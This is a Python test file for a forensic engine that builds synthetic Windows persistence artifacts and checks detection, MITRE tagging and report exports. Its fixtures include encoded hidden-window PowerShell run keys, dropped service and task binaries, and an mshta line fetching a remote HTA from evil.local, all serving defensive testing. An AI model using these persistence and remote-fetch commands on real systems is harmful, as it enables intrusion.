from __future__ import annotations

import csv
import io
import json
from datetime import datetime, timezone
from pathlib import Path
from types import SimpleNamespace
import sys

from fastapi.testclient import TestClient
from pypdf import PdfReader

ROOT = Path(__file__).resolve().parents[2]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from tests.fixtures.make_fixtures import SyntheticDissectTarget, make_synthetic_image_file
from tracegraph_engine.app import create_app
from tracegraph_engine.detectors.mitre import classify_suspicious_command
from tracegraph_engine.detectors.persistence import detect_persistence
from tracegraph_engine.parsers import (
    parse_forensic_image,
    parse_lnk_and_jumplists,
    parse_registry_persistence,
)


class _ExpandedTarget(SyntheticDissectTarget):
    def lnk(self):
        return [
            SimpleNamespace(
                lnk_mtime=datetime(2026, 11, 30, 3, 12, 0, tzinfo=timezone.utc),
                lnk_full_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                lnk_arguments="-enc SQBFAFgA",
                lnk_path=r"C:\Users\Administrator\AppData\Roaming\Microsoft\Windows\Recent\update.lnk",
                lnk_name="update.lnk",
            )
        ]

    class jumplist:
        @staticmethod
        def automatic_destination():
            return [
                SimpleNamespace(
                    lnk_mtime=datetime(2026, 11, 30, 3, 13, 0, tzinfo=timezone.utc),
                    lnk_full_path=r"C:\Users\Public\stage.exe",
                    lnk_arguments="",
                    lnk_path="5f7b5f1e01b83767.automaticDestinations-ms",
                    application_name="cmd.exe",
                )
            ]

        @staticmethod
        def custom_destination():
            return []

    def runkeys(self):
        return [
            SimpleNamespace(
                ts=datetime(2026, 11, 30, 3, 14, 0, tzinfo=timezone.utc),
                name="UpdaterHelper",
                command=r"powershell.exe -WindowStyle Hidden -enc aQBlAHgA",
                regf_key_path=r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
                username="Administrator",
            )
        ]

    def services(self):
        return [
            SimpleNamespace(
                ts=datetime(2026, 11, 30, 3, 15, 0, tzinfo=timezone.utc),
                name="SvcTempDrop",
                imagepath=r"C:\ProgramData\svc_drop.exe",
                imagepath_args="",
                objectname="LocalSystem",
                start=2,
            )
        ]

    def tasks(self):
        return [
            SimpleNamespace(
                last_run_date=datetime(2026, 11, 30, 3, 16, 0, tzinfo=timezone.utc),
                task_name="DailySync",
                app_name=r"C:\Users\Public\sync.bat",
                args="",
                task_path=r"\Microsoft\Windows\DailySync",
                run_as="SYSTEM",
                enabled=True,
            )
        ]


def test_lnk_jumplist_and_persistence_parsers_and_mitre_tagging() -> None:
    target = _ExpandedTarget()
    access_sums, access_recs = parse_lnk_and_jumplists(target)
    by_name = {s.artifact: s for s in access_sums}
    assert by_name["LNK"].status == "found"
    assert by_name["JumpLists"].status == "found"
    assert len(access_recs) == 2

    persist_sum, persist_recs = parse_registry_persistence(target)
    assert persist_sum.status == "found"
    assert persist_sum.record_count == 3
    assert {r.artifact for r in persist_recs} == {"RunKeys", "Services", "ScheduledTasks"}

    assert classify_suspicious_command("powershell.exe -enc SQBFAFgA") == ("T1059.001", "Execution")
    assert classify_suspicious_command("cmd.exe /c whoami") == ("T1059.003", "Execution")
    assert classify_suspicious_command("mshta.exe http://evil.local/a.hta") == ("T1059", "Execution")

    parsed = parse_forensic_image(Path("dummy.vhd"), target_opener=lambda _: target)
    pres = detect_persistence(
        case_id="case-test",
        host_node_id="node-host-case-test",
        parsed=parsed,
        fallback_ts="2026-11-30T03:00:00.000Z",
    )
    mitres = {f["mitre_id"] for f in pres.findings}
    assert {"T1547.001", "T1543.003", "T1053.005", "T1059.001"} <= mitres


def test_caspcore_pdf_json_csv_report_exports(tmp_path: Path) -> None:
    img = make_synthetic_image_file(tmp_path)
    app = create_app(
        db_path=tmp_path / "v1_export.db",
        auth_token="v1-tok",
        target_opener=lambda _: _ExpandedTarget(),
    )
    client = TestClient(app)
    hdr = {"Authorization": "Bearer v1-tok"}

    case_id = client.post(
        "/api/cases",
        headers=hdr,
        json={"name": "CaspCore v1 Case", "hostName": "WIN-CASP01", "examiner": "Analyst"},
    ).json()["id"]

    job_id = client.post(
        f"/api/cases/{case_id}/ingest",
        headers=hdr,
        json={"imagePath": str(img), "examiner": "Analyst"},
    ).json()["jobId"]
    with client.stream("GET", f"/api/jobs/{job_id}/events", headers=hdr) as resp:
        assert any('"completed"' in line for line in resp.iter_lines())

    # JSON export
    json_resp = client.get(f"/api/cases/{case_id}/report/export?format=json", headers=hdr)
    assert json_resp.status_code == 200
    payload = json.loads(json_resp.text)
    assert payload["generator"] == "TraceGraph v1.0 by CaspCore"
    assert payload["readOnlyVerified"] is True
    assert len(payload["ghostNodes"]) >= 1
    assert len(payload["findingsTimeline"]) >= 3

    # CSV export
    csv_resp = client.get(f"/api/cases/{case_id}/report/export?format=csv", headers=hdr)
    assert csv_resp.status_code == 200
    rows = list(csv.reader(io.StringIO(csv_resp.text)))
    assert rows[0][0] == "case_id"
    assert len(rows) >= 2

    # CaspCore-branded PDF export
    pdf_resp = client.get(f"/api/cases/{case_id}/report/export?format=pdf", headers=hdr)
    assert pdf_resp.status_code == 200
    reader = PdfReader(io.BytesIO(pdf_resp.content))
    text = "\n".join(p.extract_text() or "" for p in reader.pages)
    assert "CaspCore" in text
    assert "READ-ONLY VERIFIED" in text
    assert "Reconstructed Ghost Nodes" in text
